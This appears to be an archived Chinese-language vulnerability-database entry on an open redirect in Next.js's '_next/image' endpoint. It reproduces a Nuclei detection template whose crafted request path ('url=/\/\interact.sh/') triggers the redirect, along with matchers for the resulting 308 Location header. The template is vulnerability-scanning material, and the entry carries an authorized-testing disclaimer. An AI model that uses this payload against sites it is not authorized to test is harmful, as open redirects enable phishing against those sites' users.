---
title: 'nextjs-redirect: Next.js <1.2.3 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: zeit
product: nextjs-redirect
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nextjs-redirect.yaml
biupoc_url: https://poc.biu.life/ti/2hZtBGJdDriBbHQAHuAJuRjA9gIkjgM2vzC0CJEg_yOcDTnMC7cEk9zeeByZyPo9sif0ZhYfZzKRSxMifyy4IA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/nextjs-redirect.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/vulnerabilities/other/nextjs-redirect.yaml
---

# nextjs-redirect: Next.js <1.2.3 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2hZtBGJdDriBbHQAHuAJuRjA9gIkjgM2vzC0CJEg_yOcDTnMC7cEk9zeeByZyPo9sif0ZhYfZzKRSxMifyy4IA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：nextjs-redirect
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Next.js contains an open redirect via “_next/image” due to improper path parsing.

## PoC

```yaml
id: nextjs-redirect

info:
  name: Next.js <1.2.3 - Open Redirect
  author: DhiyaneshDk
  severity: medium
  description: Next.js contains an open redirect via “_next/image” due to improper path parsing.
  remediation: Upgrade to Next.js version 1.2.3 or higher.
  reference:
    - https://github.com/netlify/netlify-ipx/security/advisories/GHSA-9jjv-524m-jm98
    - https://samcurry.net/universal-xss-on-netlifys-next-js-library/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
    cpe: cpe:2.3:a:zeit:next.js:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: html:"/_next/static"
    product: next.js
    vendor: zeit
  tags: redirect,nextjs,xss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/_next/image?url=/\/\interact.sh/&q=100&w=128&h=128'

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Location: /\/\/interact.sh'

      - type: status
        status:
          - 308
# digest: 4a0a00473045022100b185f08167632fc3b126635ada113c1e8edd4fcf3cea19d3ebe5d49607239dbe022003d3c92ca7586862fa073c1d095604eb1c86acd74e80f9b03cc96f526e7c749b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nextjs-redirect-next-js-1-2-3-open-redirect.yaml`](../../pocs/2025/2025_nextjs-redirect-next-js-1-2-3-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nextjs-redirect.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/nextjs-redirect.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/vulnerabilities/other/nextjs-redirect.yaml
